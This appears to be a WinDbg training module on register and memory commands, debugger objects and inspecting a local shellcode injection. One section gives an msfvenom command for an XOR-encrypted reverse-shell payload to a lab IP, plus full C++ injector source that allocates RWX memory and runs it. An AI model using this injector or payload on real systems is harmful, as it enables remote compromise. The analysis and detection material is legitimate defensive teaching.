rax=0000000000000000 rbx=00007ffe4f3f5910 rcx=00007ffe4f36da04
rdx=0000000000000000 rsi=0000000000000010 rdi=00000059549c1000
rip=00007ffe4f3a0820 rsp=00000059547af3a0 rbp=0000000000000000
 r8=00000059547af398  r9=0000000000000000 r10=0000000000000000
r11=0000000000000246 r12=0000000000000040 r13=0000000000000000
r14=00007ffe4f3f5800 r15=000001aa1f440000
iopl=0         nv up ei pl zr na po nc
cs=0033  ss=002b  ds=002b  es=002b  fs=0053  gs=002b             efl=00000246
```

### rX (Register States)

The `rX` command displays the [SIMD](https://en.wikipedia.org/wiki/Single_instruction,_multiple_data) registers states.


```shell
0:000> rX

xmm0=0 0 0 0
xmm1=4.59037e-041 -1.11391e+013 4.59037e-041 -1.11417e+013
xmm2=0 0 0 0
xmm3=0 0 0 0
xmm4=0 0 0 0
xmm5=0 0 0 0
xmm6=0 0 0 0
xmm7=0 0 0 0
<SNIP>
```

We can access the value of a single register as follows. In this case, we want to know the value of the debug register ``DR1`` and the value of the instruction pointer.

```shell
0:000> r @dr1
dr1=0000000000000000

0:000> r @rip
rip=00007ffe4f3a0820
```

Following the [x64 Windows calling convention](https://learn.microsoft.com/en-us/cpp/build/x64-calling-convention?view=msvc-170), when called, the first four parameters of a function are respectively passed to `RCX`, `RDX`, `R8` and `R9`, additional parameters are stored on the stack. Let's suppose we have the following parameters when calling the [VirtualAlloc](https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualalloc) function and that we have set a breakpoint on it:


```cpp
LPVOID lpAddress = VirtualAlloc(NULL, 2048, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
```

Once the breakpoint is hit on `VirtualAlloc`, we observe by displaying the registers' values that contain the parameters specified in the function:

```shell
0:000> r @rcx
rcx=0000000000000000    -> NULL

0:000> r @rdx
rdx=0000000000000800    -> 2048 in hex

0:000> r @r8
r8=0000000000003000     -> MEM_COMMIT | MEM_RESERVE

0:000> r @r9
r9=0000000000000004     -> PAGE_READWRITE
```

We correctly obtain the size of the region we wish to allocate in its decimal value from the second parameter, i.e., `RDX`:

```shell
0:024> dx @rdx,d

@rdx,d           : 2048 [Type: unsigned __int64]
```


### gle (Get Last Error)

In WinDbg, [!gle](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/-gle) stands for "`Get Last Error`". It retrieves and displays the last error code for the current thread, which is the value returned by the Windows API function [`GetLastError()`](https://learn.microsoft.com/en-us/windows/win32/api/errhandlingapi/nf-errhandlingapi-getlasterror). This error code can help diagnose the cause of the most recent failure in the thread's execution:

```shell
0:003> !gle

LastErrorValue: (Win32) 0 (0) - The operation was successful.
LastStatusValue: (NTSTATUS) 0 - STATUS_SUCCESS
```

---

## Memory Data Formating & Manipulation


### db (Display Memory)

The [db](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/d--da--db--dc--dd--dd--df--dp--dq--du--dw--dw--dyb--dyd--display-memor) command displays memory as an array of bytes. Here, we're displaying the first bytes of the DOS header of the process we're debugging as a sequence of bytes, with ``00007ff7`b3130000`` being the base address of the process image in memory:

```shell
0:003> db 00007ff7`b3130000

00007ff7`b3130000  4d 5a 90 00 03 00 00 00-04 00 00 00 ff ff 00 00  MZ..............
00007ff7`b3130010  b8 00 00 00 00 00 00 00-40 00 00 00 00 00 00 00  ........@.......
00007ff7`b3130020  00 00 00 00 00 00 00 00-00 00 00 00 00 00 00 00  ................
00007ff7`b3130030  00 00 00 00 00 00 00 00-00 00 00 00 f8 00 00 00  ................
00007ff7`b3130040  0e 1f ba 0e 00 b4 09 cd-21 b8 01 4c cd 21 54 68  ........!..L.!Th
00007ff7`b3130050  69 73 20 70 72 6f 67 72-61 6d 20 63 61 6e 6e 6f  is program canno
00007ff7`b3130060  74 20 62 65 20 72 75 6e-20 69 6e 20 44 4f 53 20  t be run in DOS 
00007ff7`b3130070  6d 6f 64 65 2e 0d 0d 0a-24 00 00 00 00 00 00 00  mode....$.......
```

The number of elements displayed can be adjusted with `L`. In this case, only the first two bytes are shown:

```shell
0:003> db 00007ff7`b3130000 L2

00007ff7`b3130000  4d 5a                                            MZ
```

`dw` displays memory as an array of words (16-bit values):

```shell
0:003> dw 00007ff7`b3130000

00007ff7`b3130000  5a4d 0090 0003 0000 0004 0000 ffff 0000
00007ff7`b3130010  00b8 0000 0000 0000 0040 0000 0000 0000
00007ff7`b3130020  0000 0000 0000 0000 0000 0000 0000 0000
00007ff7`b3130030  0000 0000 0000 0000 0000 0000 00f8 0000
00007ff7`b3130040  1f0e 0eba b400 cd09 b821 4c01 21cd 6854
00007ff7`b3130050  7369 7020 6f72 7267 6d61 6320 6e61 6f6e
00007ff7`b3130060  2074 6562 7220 6e75 6920 206e 4f44 2053
00007ff7`b3130070  6f6d 6564 0d2e 0a0d 0024 0000 0000 0000
```

`dd` displays memory as an array of double words (32-bit values):

```shell
0:003> dd 00007ff7`b3130000 L8

00007ff7`b3130000  00905a4d 00000003 00000004 0000ffff
00007ff7`b3130010  000000b8 00000000 00000040 00000000
```

`dq` command displays memory as an array of quad words (64-bit values):

```shell
0:003> dq 00007ff7`b3130000 L6

00007ff7`b3130000  00000003`00905a4d 0000ffff`00000004
00007ff7`b3130010  00000000`000000b8 00000000`00000040
00007ff7`b3130020  00000000`00000000 00000000`00000000
```

The `dp` command displays memory as an array of pointers:

```shell
0:024> dp @rsp L8

000000a7`c240cff8  00007fff`912aa6f8 00000000`00000100
000000a7`c240d008  00007fff`67e19e5d 00000000`00000200
000000a7`c240d018  00007fff`67e94690 000001f7`00001000
000000a7`c240d028  000001f7`00000004 000001f7`22ea0020
```

### eb (Enter bytes into Memory)

It is also possible to modify the process memory. The [eb](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/e--ea--eb--ed--ed--ef--ep--eq--eu--ew--eza--ezu--enter-values-) command writes a sequence of bytes to a specified memory address. In this instance, we want to replace the character string at the beginning of a DOS header with the string "Hack The Box" instead of MZ. To achieve this, we substitute the bytes using the `eb` command as follows:

```shell
0:003> db 00007ff7`b3130000 L16
00007ff7`b3130000  4d 5a 90 00 03 00 00 00-04 00 00 00 ff ff 00 00  MZ..............
00007ff7`b3130010  90 00 00 00 00 00                                ......


0:003> eb 00007ff7`b3130000 48 61 63 6B 20 54 68 65 20 42 6F 78


0:003> db 00007ff7`b3130000 L16
00007ff7`b3130000  48 61 63 6b 20 54 68 65-20 42 6f 78 ff ff 00 00  Hack The Box....
00007ff7`b3130010  90 00 00 00 00 00                                ......
```

Various commands can be utilized to modify memory using different data formats:

- `ew` writes 16-bit words to a specified memory address

- `ed` writes 32-bit double words to a specified memory address

- `eq` writes 64-bit quad words to a specified memory address

The `ea` command writes an ASCII string to a specified memory address:

```shell
0:003> db 00007ff7`b3130000 L10
00007ff7`b3130000  4d 5a 90 00 03 00 00 00-04 00 00 00 ff ff 00 00  MZ..............


0:003> ea 00007ff7`b3130000 "Hack The Box"


0:003> db 00007ff7`b3130000 L10
00007ff7`b3130000  48 61 63 6b 20 54 68 65-20 42 6f 78 ff ff 00 00  Hack The Box....
```


### s (Search)

The [s](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/s--search-memory-) (search) command is used to search for a specific sequence of bytes in memory. It allows us to locate patterns of data within a specified memory range, which can be useful for finding specific strings. The `-a` option is used with the `s` command to specify that the search should be conducted for ASCII or Unicode strings rather than a raw byte pattern. In the following example, we will search for the DOS/PE header signatures within the process in two different ways:

```shell
0:000> lm m Program
Browse full module list
start             end                 module name
00007ff6`d5220000 00007ff6`d5228000   Program  C (private pdb symbols)

0:000> s 00007ff6`d5220000 00007ff6`d5228000 4D 5A
00007ff6`d5220000  4d 5a 90 00 03 00 00 00-04 00 00 00 ff ff 00 00  MZ..............

0:000> s -a 00007ff6`d5220000 00007ff6`d5228000 "PE"
00007ff6`d52200f8  50 45 00 00 64 86 06 00-94 0f 9c 66 00 00 00 00  PE..d......f....
```


### !address (Memory Address Information)

The [!address](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/-address) command provides a summary of the process's memory regions. It shows information such as base addresses, sizes, [protection attributes](https://learn.microsoft.com/en-us/windows/win32/memory/memory-protection-constants), and [states](https://learn.microsoft.com/en-us/windows/win32/api/winnt/ns-winnt-memory_basic_information) (e.g., reserved, committed, or free) for the different memory blocks.

```shell
0:000> !address

        BaseAddress      EndAddress+1        RegionSize     Type       State                 Protect             Usage
--------------------------------------------------------------------------------------------------------------------------
+        0`00000000        0`7ffe0000        0`7ffe0000             MEM_FREE    PAGE_NOACCESS                      Free       
+        0`7ffe0000        0`7ffe1000        0`00001000 MEM_PRIVATE MEM_COMMIT  PAGE_READONLY                      Other      [User Shared Data]
+        0`7ffe1000        0`7ffe9000        0`00008000             MEM_FREE    PAGE_NOACCESS                      Free       
+        0`7ffe9000        0`7ffea000        0`00001000 MEM_PRIVATE MEM_COMMIT  PAGE_READONLY                      <unknown>  [HalT..........H.]
+        0`7ffea000       f0`5fae0000       ef`dfaf6000             MEM_FREE    PAGE_NOACCESS                      Free       
+       f0`5fae0000       f0`5fbda000        0`000fa000 MEM_PRIVATE MEM_RESERVE                                    Stack      [~0; 2a6c.7034]
        f0`5fbda000       f0`5fbdd000        0`00003000 MEM_PRIVATE MEM_COMMIT  PAGE_READWRITE | PAGE_GUARD        Stack      [~0; 2a6c.7034]
        f0`5fbdd000       f0`5fbe0000        0`00003000 MEM_PRIVATE MEM_COMMIT  PAGE_READWRITE                     Stack      [~0; 2a6c.7034]
<SNIP>
```

The `!address -summary` command provides a summarized overview of memory regions:

```shell
0:000> !address -summary

--- Usage Summary ---------------- RgnCount ----------- Total Size -------- %ofBusy %ofTotal
Free                                     21     7ffe`fced8000 ( 127.996 TB)          100.00%
<unknown>                                11        1`0231a000 (   4.034 GB)  99.66%    0.00%
Image                                    33        0`006d1000 (   6.816 MB)   0.16%    0.00%
Stack                                    12        0`00400000 (   4.000 MB)   0.10%    0.00%
MappedFile                                6        0`001c8000 (   1.781 MB)   0.04%    0.00%
Heap                                      3        0`0010f000 (   1.059 MB)   0.03%    0.00%
Other                                     6        0`0004b000 ( 300.000 kB)   0.01%    0.00%
TEB                                       4        0`0000a000 (  40.000 kB)   0.00%    0.00%
PEB                                       1        0`00001000 (   4.000 kB)   0.00%    0.00%
<SNIP>
```

The `!address <address>` command provides detailed information about the memory region to which a specific address belongs:

```shell
0:000> !address 000000f0`5fbdfd48

Usage:                  Stack
Base Address:           000000f0`5fbdd000
End Address:            000000f0`5fbe0000
Region Size:            00000000`00003000 (  12.000 kB)
State:                  00001000          MEM_COMMIT
Protect:                00000004          PAGE_READWRITE
Type:                   00020000          MEM_PRIVATE
Allocation Base:        000000f0`5fae0000
Allocation Protect:     00000004          PAGE_READWRITE
More info:              ~0k
```


We can search for all regions with a specific protection type using the `-f` parameter. In the following example, we want to retrieve all regions that have been assigned the `PAGE_EXECUTE_READ` protection:

```shell
:000> !address -f:PAGE_EXECUTE_READ

        BaseAddress      EndAddress+1        RegionSize     Type       State                 Protect             Usage
--------------------------------------------------------------------------------------------------------------------------
    7ff7`0ee11000     7ff7`0ee13000        0`00002000 MEM_IMAGE   MEM_COMMIT  PAGE_EXECUTE_READ                  Image      [htb_exp1; "htb_exp1.exe"]
    7ffc`bc3f1000     7ffc`bc43c000        0`0004b000 MEM_IMAGE   MEM_COMMIT  PAGE_EXECUTE_READ                  Image      [TextShaping; "C:\WINDOWS\SYSTEM32\TextShaping.dll"]
    7ffc`bff21000     7ffc`bffd2000        0`000b1000 MEM_IMAGE   MEM_COMMIT  PAGE_EXECUTE_READ                  Image      [textinputframework; "C:\WINDOWS\SYSTEM32\textinputframework.dll"]
    7ffc`ccc21000     7ffc`ccc75000        0`00054000 MEM_IMAGE   MEM_COMMIT  PAGE_EXECUTE_READ                  Image      [MSVCP140; "C:\WINDOWS\SYSTEM32\MSVCP140.dll"]
    7ffc`ccd01000     7ffc`ccd05000        0`00004000 MEM_IMAGE   MEM_COMMIT  PAGE_EXECUTE_READ                  Image      [VCRUNTIME140_1; "C:\WINDOWS\SYSTEM32\VCRUNTIME140_1.dll"]
	
```

### !heap (List Heap)

The [!heap](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/-heap) command lists all active allocated heaps in the process. Each listed address represents the starting point of a different heap:

```shell
0:024> !heap
        Heap Address      NT/Segment Heap

    000001f708a80000              NT Heap
    000001f708840000              NT Heap
    000001f708d70000              NT Heap
    000001f70a6e0000              NT Heap
    000001f70a860000              NT Heap
    000001f70ace0000              NT Heap
    000001f70a7e0000              NT Heap
    000001f722f20000              NT Heap
```


# Inspecting a Local Code Injection

In this section, we'll look at a simple code injection with local scope. This means the injector injects the malicious code into its memory space. The program must first have allocated enough space to contain the code and assign the necessary protections so that it can execute.

---

## Generate Shellcode

In the following example, we'll generate a simple x64 Windows shellcode using `msfvenom`, which aims to trigger a reverse shell to a remote server whose address is `192.168.158.21` (or the address in the `tun0` interface). The generated shellcode will be XOR-encrypted, and the decryption key will be `v3ry5tR0nGD3cr1pt10nK3y`.

```shell
msfvenom -p windows/x64/shell_reverse_tcp -a x64 --platform windows LHOST=192.168.158.21 LPORT=4444 -f c -e generic/none --encrypt xor --encrypt-key v3ry5tR0nGD3cr1pt10nK3y
```

## Build Shellcode Injector

Next, we are going to build our simple shellcode injector, which will allocate sufficient memory space using `VirtualAlloc`, assign it `RWX` (Read, Write & Execute) permissions, copy the shellcode into the allocated space using `memcpy`, and execute it by dereferencing the pointer to the shellcode memory space. The `xorDecrypt` function will decrypt the shellcode using the decryption key.



The compiled program can be found in the `Resources` of the module.

```cpp
#include <stdio.h>
#include <windows.h>
#include <string.h>

void xorDecrypt(unsigned char* data, int length, const char* key) {
    int keyLength = strlen(key);
    for (int i = 0; i < length; i++) {
        data[i] = data[i] ^ key[i % keyLength];
    }
}

int main() {

    // Copy your shellcode here
    unsigned char buf[] = 
        "\x8a\x7b\xf1\x9d\xc5\x9c\...";

    int bufLength = sizeof(buf) - 1;
    xorDecrypt(buf, bufLength, "v3ry5tR0nGD3cr1pt10nK3y");

    void* exec = VirtualAlloc(0, bufLength, MEM_COMMIT, PAGE_EXECUTE_READWRITE);
    memcpy(exec, buf, bufLength);

    ((void(*)())exec)();
    
    return 0;
}
```

We can compile the program using [mingw-x64](https://packages.debian.org/search?keywords=mingw-w64) as follows:

```shell
x86_64-w64-mingw32-g++ injector.c -o LocalInject.exe -O2
```


<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the target (VM), we can locate the samples and tools at the following paths:</u>

- **LocalInject.exe Sample**: `C:\Tools\windbg-module\LocalInject.exe`
- **LegitService.exe Sample**: `C:\Tools\windbg-module\LegitService.exe`
- **SpeakEasy**: `C:\Program Files\Python312\Scripts\speakeasy.exe`

**Note**: WinDbg shortcut is placed on the desktop in the target (VM).


---



Once we have compiled this code and uploaded our malware injector to the host, we can run it. Nothing appears on the console; our injector has successfully injected its shellcode into memory and is now attempting to connect to the Meterpreter address we specified earlier.


---

## Debugging in WinDbg

We now want to be notified when the shellcode, once executed, wants to create a child process. After some research, it turns out that the [CreateProcessA](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createprocessa) function can do that. 

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">The Win32 API documentation is a vital resource for analysis. When interested in a specific task, we must identify the functions executing that task, their arguments, potential returns, and other relevant information.</p>
    </div>
</div>

Let's now examine the `CreateProcessA` function using the `x` command to find the function being contained in the `kernelbase.dll` library:

```shell
0:000> x *!CreateProcessA

00007ffc`42d79680 KERNELBASE!CreateProcessA (CreateProcessA)
```

We now set the breakpoint on the function with the `bp` command:

```shell
0:000> bp kernelbase!CreateProcessA
```

Let's now run the program with `g` until we reach the breakpoint:

```shell
0:000> g

ModLoad: 00007ffc`44170000 00007ffc`4420c000   C:\WINDOWS\System32\sechost.dll
ModLoad: 00007ffc`43de0000 00007ffc`43f06000   C:\WINDOWS\System32\RPCRT4.dll
ModLoad: 00007ffc`44210000 00007ffc`4427b000   C:\WINDOWS\System32\ws2_32.DLL
ModLoad: 00007ffc`42280000 00007ffc`422ea000   C:\WINDOWS\system32\mswsock.dll

Breakpoint 0 hit

KERNELBASE!CreateProcessA:
00007ffc`42d79680 4c8bdc          mov     r11,rsp
```

Our breakpoint has been reached, and the program has returned to the debugger. Therefore, a call to the `CreateProcessA` function has been made, and we can debug the process state to learn more about this function's call context.

At the same time, we can see that the program has loaded four modules, although we didn't specify that we wanted these modules to be loaded in the injector code. The shellcode itself loaded these modules as it needed them to operate. This is because shellcodes must be self-sufficient and independent of where they are located and executed; a shellcode will, therefore, load the modules it needs and resolve the function pointers it needs from these modules.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">This method is also used to hide functions from the import table. A program can load libraries and resolve pointers to functions it needs in runtime so that they don't appear in the import table.
    </div>
</div>

Let's now take a look at the call stack to find out which make a call to `CreateProcessA` by displaying the stack frame using the `k` command:

```shell
0:000> k

 # Child-SP          RetAddr               Call Site
00 0000003e`0a2ff678 00007ffc`437dcac4     KERNELBASE!CreateProcessA
01 0000003e`0a2ff680 00000231`e6250195     KERNEL32!CreateProcessAStub+0x54
02 0000003e`0a2ff6e0 0000003e`0a2ff7b0     0x00000231`e6250195
03 0000003e`0a2ff6e8 00000000`00000000     0x0000003e`0a2ff7b0
```

We have observed that the first two function addresses (from the bottom) have not been resolved into symbols, as the debugger hasn't found any associated symbols for them, which seems unusual. These addresses are unbacked, meaning they are not contained or exported by any known module and do not adhere to the addressing scheme for user-land modules (they do not start with `0x7FF`).

If we look at the location of this address in WinDbg's memory view, we'll notice that it belongs to a block of instructions in memory, which is nothing else than our shellcode once decrypted.

![WinDbg interface showing command and memory windows. Command window lists module loads, breakpoints, and stack trace with KERNELBASE!CreateProcessA. Memory window displays hexadecimal data at address 0x00000231e6250195. Highlighted address links stack trace to memory content.](images/module-300-020.png)

At one stage of its execution, the shellcode's thread called the `CreateProcessA` function to spawn a `cmd.exe` process in order to redirect the input/output of the process to the Meterpreter.

We can also use `!address -f` command to find regions with `RWX` protection. The command returns a single region, which corresponds to the shellcode.

```shell
0:000> !address -f:PAGE_EXECUTE_READWRITE

        BaseAddress      EndAddress+1        RegionSize     Type       State                 Protect             Usage
--------------------------------------------------------------------------------------------------------------------------
     198`e5610000      198`e5611000        0`00001000 MEM_PRIVATE MEM_COMMIT  PAGE_EXECUTE_READWRITE             <unknown>  [H..XeH.......3.H]
```

The `!address` command can also give us information about the region to which the address belongs, including its size. For example, we can check the information related to the unresolved function address we got in the `CreateProcess` call stack:

```shell
0:000> !address 0x00000231`e6250195

<SNIP>
Region Size:            00000000`00001000 (   4.000 kB)
State:                  00001000          MEM_COMMIT
Protect:                00000040          PAGE_EXECUTE_READWRITE
Type:                   00020000          MEM_PRIVATE
Allocation Base:        00000231`e6250000
Allocation Protect:     00000040          PAGE_EXECUTE_READWRITE
```

---

## Dump memory containing Shellcode

We can use [.writemem](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/-writemem--write-memory-to-file-) to dump the contents of this memory portion into a file, specifying the output directory, the starting address, and the dump's size.

We consider the `Allocation Base` address specified in the above output, i.e., ``00000231`e6250000``, and dump the entire region, i.e., 4096 (`0x1000`) bytes:

```shell
0:000> .writemem C:\Users\Administrator\Desktop\shellcode.dmp 00000231`e6250000 L1000

Writing 1000 bytes..
```

This will write the contents of this memory portion to the file `C:\Users\Administrator\Desktop\shellcode.dmp`. We can analyze this shellcode using [speakeasy](https://github.com/mandiant/speakeasy).

```shell
C:\Users\Administrator\Desktop> speakeasy -t shellcode.dmp -r -a x64

* exec: shellcode
0x10fe: 'kernel32.LoadLibraryA("ws2_32")' -> 0x78c00000
0x110f: 'ws2_32.WSAStartup(0x101, 0x1203e08)' -> 0x0
0x112b: 'ws2_32.WSASocketA("AF_INET", "SOCK_STREAM", 0x0, 0x0, 0x0, 0x0)' -> 0x4
0x1140: 'ws2_32.connect(0x4, "192.168.158.21:4444", 0x10)' -> 0x0
0x1195: 'kernel32.CreateProcessA(0x0, "cmd", 0x0, 0x0, 0x1, 0x0, 0x0, 0x0, 0x1203f38, 0x1203f20)' -> 0x1
0x11a5: 'kernel32.WaitForSingleObject(0x220, 0xffffffffffffffff)' -> 0x0
0x11b2: 'kernel32.GetVersion()' -> 0x1db10106
0x11cc: 'kernel32.ExitProcess(0x0)' -> 0x0
* Finished emulating
```

This analysis shows us the Windows API functions used and the IP address where it tries to connect. We can also upload the shellcode dump to [VirusTotal](https://www.virustotal.com/gui/), and see if any signatures are recognized:

![VirusTotal analysis of "shellcode.dmp" shows 18/61 detections, labeled as "trojan.marte/shellcode" with categories "trojan" and family labels "marte," "shellcode," "metasploit." Security vendors' analysis includes various detections like "Generic.ShellCode.Metasploit" and "Python:Elf-A [Expl]."](images/module-300-021.png)

This quick and simple example shows that with just a few commands, we can already detect an IOC and extract a payload injected into memory for further analysis. We jump straight to dissecting the process behavior, where it would have taken us a long time to analyze/reverse it statically if the binary had been obfuscated/packed.

---

## A Note on Debugging Flags

A process of malware can employ various techniques to detect if it is being debugged or not. These techniques can involve checking specific flags or using certain API functions to determine the presence of a debugger. Malware can, therefore, delay or simply stop the execution of its payload once it has detected that its behavior is potentially being observed. Below is a summary of common debugging detection methods used by malware that leverage debugging flags.

1. Special flags could indicate whether a process is being debugged. For instance, a process can check the PEB's `BeingDebugged` member to establish whether or not the process is under debugger's control. This member is located at offset `0x2` within the `PEB` structure:

```shell
    0:024> dt _PEB @$peb BeingDebugged
    ntdll!_PEB
    +0x002 BeingDebugged : 0x1 ''
```

    A process can either read the value of this member directly from the process's PEB offset or use the [isDebuggerPresent](https://learn.microsoft.com/en-us/windows/win32/api/debugapi/nf-debugapi-isdebuggerpresent) API, which will do the same for it as shown below:
    
```shell
    KERNELBASE!IsDebuggerPresent:
    00007ffd`98707530 65488b042560000000 mov   rax,qword ptr gs:[60h]
    00007ffd`98707539 0fb64002        movzx   eax,byte ptr [rax+2]
    00007ffd`9870753d c3              ret
```

    It is possible to set the value of PEB's member `BeingDebugged` to False (`0x0`) as follows to trick a process into reading this value:

```shell
    eb @$peb+0x2 0x0
```

2. The [CheckRemoteDebuggerPresent](https://learn.microsoft.com/en-us/windows/win32/api/debugapi/nf-debugapi-checkremotedebuggerpresent) function is another Windows API function used to determine if a debugger is attached to the current process or another specified process on the same machine. 

```shell
    BOOL CheckRemoteDebuggerPresent(
    [in]      HANDLE hProcess,
    [in, out] PBOOL  pbDebuggerPresent
    );
```

   The `pbDebuggerPresent` parameter is a pointer to a `BOOL` variable that will be set to `TRUE` if a debugger is detected, or `FALSE` otherwise.

<br>

2. The PEB's `NtGlobalFlag` member can also indicate the presence of a debugger. It is not a boolean but an unsigned integer. This field is modified only when the program has been launched from a debugger, so attaching the debugger to a running program will not alter the flag.

    Here are the values of the flags that are added together to form the value of `NtGlobalFlag` when launched from a debugger and which provide information on aspects of the process heap: 

    - `FLG_HEAP_ENABLE_TAIL_CHECK` = `0x10`

    - `FLG_HEAP_ENABLE_FREE_CHECK` = `0x20`

    - `FLG_HEAP_VALIDATE_PARAMETERS` = `0x40`

    `NTGlobalFlag` value for a program not launched from the WinDbg but to which the debugger was attached:

```shell
    0:024> dt _PEB @$peb NtGlobalFlag
	
    ntdll!_PEB
    +0x0bc NtGlobalFlag : 0
```

   The `NtGlobalFlag` value for a program launched from WinDbg (sum of the three flags) is as follows:
	
```shell
    0:000> dt _PEB @$peb NtGlobalFlag
	
    ntdll!_PEB
    +0x0bc NtGlobalFlag : 0x70
```

    In this way, malware can then check the member value and stop execution if it is not equal to `0`.

Check Point's [Anti-Debug Tricks](https://anti-debug.checkpoint.com/) website lists a wide range of techniques a process can use to find out if it is being debugged. Take the time to browse through them and even implement them.

![Check Point Research "Anti-Debug Tricks" page with icons for Debug Flags, Object Handles, Exceptions, Timing, Process Memory, Assembly Instructions, Interactive Checks, and Misc.](images/module-300-022.png)

The aim here is to show that malware can "easily" know if it is being debugged and hide its malicious activities if it is. Later in this module, we'll look at some debugging technologies that are less noisy and which leave fewer footprints.


# Debugger Objects

WinDbg offers several [Built-in Debugger Objects](https://learn.microsoft.com/en-us/windows-hardware/drivers/debugger/using-linq-with-the-debugger-objects) that provide key insights into the current debugging session. These objects simplify interaction with the debugger's data, making accessing information about the session, processes, threads, and other things easier and more efficient. This section aims to explore some of these objects, understand their functionality, and see how they can replace the use of other commands or ambiguous expressions.

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>


We can attach the debugger to a running process, such as `powershell.exe`, or by starting a process from the WinDbg menu, to explore some of these objects.

Remember that `dx` stands for "Display Debugger Object Model Expression", and this command is specifically designed to facilitate interaction with objects. Using the `dx` command, we can explore the contents of ``@$debuggerRootNamespace`` which represents the top-level object:    


```shell
0:000> dx

@$debuggerRootNamespace                
    Debugger        
        Sessions        
        Settings        
        State           
        Utility         
        LastEvent       
```

Each of these objects contains member objects that span multiple sub-levels. Each member object provides information about a specific aspect of the debugging session. 

---

## Sessions Object

The `Sessions` object includes data related to the debugging environment, such as whether it is a user-mode or kernel-mode debugging session, the architecture of the target machine, its Windows version, and more:

```shell
0:000> dx -r3 Debugger.Sessions[0x0].OS,d
Debugger.Sessions[0x0].OS,d                
    BuildString      : 19041.1.amd64fre.vb_release.191206-1406
        Length           : 39
    Version         
        Version          : 10.0.19045.0
            Length           : 12
        Details         
            PlatformId       : 2
            Major            : 10
            Minor            : 0
            Build            : 19045


0:000> dx -r3 Debugger.Sessions[0x0].Attributes.Machine
Debugger.Sessions[0x0].Attributes.Machine                
    FullName         : x64
        Length           : 0x3
    AbbrevName       : AMD64
        Length           : 0x5
    PageSize         : 0x1000
    PointerSize      : 0x8
    IsBigEndian      : false
    KernelObjects
```

---

## Utility Object


The `Utility` object primarily contains utility functions that enable various tasks related to data formatting, execution flow control, and debugging operations. Later, we will explore how to use some of these functions in different scenarios:

```shell
0:000> dx -r2 Debugger.Utility

Debugger.Utility                
    Collections     
        FromListEntry    [FromListEntry(ListEntry, [<ModuleName | ModuleObject>], TypeName, FieldExpression) - [...]
        CreateArray      [CreateArray([value]...) - [...]
    Control         
        ExecuteCommand   [ExecuteCommand(command) - [...]
        SetBreakpointAtSourceLocation [SetBreakpointAtSourceLocation(source_file, source_line, (opt) module_name) - [...]
        SetBreakpointAtOffset [SetBreakpointAtOffset(function_name, function_offset, (opt) module_name) - [...]
        [...]	
```

---

## Settings Object


The `Settings` object contains information related to the debugger's configuration, such as loaded extensions, symbol paths, and other configuration details:

```shell
0:000> dx -r1 Debugger.Settings

Debugger.Settings                
    Debug           
    Display         
    EngineInitialization
    Extensions      
    Input           
    Plugins         
    Sources         
    Symbols         
    AutoSaveSettings : false
```

---

## LastEvent Object


The `LastEvent` object provides details about the most recent event that occurred, such as the triggering of a breakpoint or an exception:

```shell
0:000> dx -r1 Debugger.LastEvent

@$debuggerRootNamespace.Debugger.LastEvent                
    DebugEventType   : 0x1
    DebugEventTypeDescription : Hit breakpoint 0
    Session          : Live user mode: <Local>
    Process          : process.exe [Switch To]
    Thread           : process!mainCRTStartup (00007ff7`02ca14d0)  [Switch To]
```

These objects and their underlying sub-objects offer a wide range of information, encompassing everything we might need. Feel free to explore them further.

---

## State Object

The `State` object groups together various data, variables, and second-level objects related to the current state of the process being debugged. This object will be our primary focus in this and upcoming sections.

```shell
0:028> dx Debugger.State

Debugger.State                
    DebuggerInformation
    DebuggerVariables
    FunctionAliases 
    PseudoRegisters 
    Scripts         
    UserVariables   
    Views           
    ExtensionGallery
```

It stores the values of [pseudo-registers](https://learn.microsoft.com/en-us/windows-hardware/drivers/debuggercmds/pseudo-register-syntax), some of which we have already used, such as `@$teb` or `@$peb`. The following command provides a comprehensive list of all available pseudo-registers. Another interesting pseudo-register is `@$exentry`, which indicates the entry point of the process:

```shell
0:028> dx -r1 Debugger.State.PseudoRegisters.General

exp              : Unable to access pseudo-register
    ea               : Unable to access pseudo-register
    ea2              : Unable to access pseudo-register
    p                : Unable to access pseudo-register
    ra               : 0x7ffb4aca735e : 0xeb [Type: unsigned char *]
    thread           : 0x735f88d000 [Type: _TEB *]
    proc             : 0x735f84e000 [Type: _PEB *]
    teb              : 0x735f88d000 [Type: _TEB *]
    peb              : 0x735f84e000 [Type: _PEB *]
    tid              : 0x588 [Type: unsigned int]
    tpid             : 0x11c4 [Type: unsigned int]
    exentry          : 0x7ff77ca14eb0 : 0x48 [Type: unsigned char *]
    <SNIP>
```

---

### Debugger Variables

The `DebuggerVariables` contains the current variables of the debug session, including both built-in variables and user-defined variables:

```shell
0:026> dx Debugger.State.DebuggerVariables

cursession       : Live user mode: <Local>
    curprocess       : powershell.exe [Switch To]
    curthread        : ntdll!DbgUiRemoteBreakin (00007ffb`4aca7310)  [Switch To]
    scripts         
    scriptContents   : [object Object]
    vars            
    curstack        
    curframe         : ntdll!DbgBreakPoint [Switch To]
    curregisters    
    debuggerRootNamespace
```

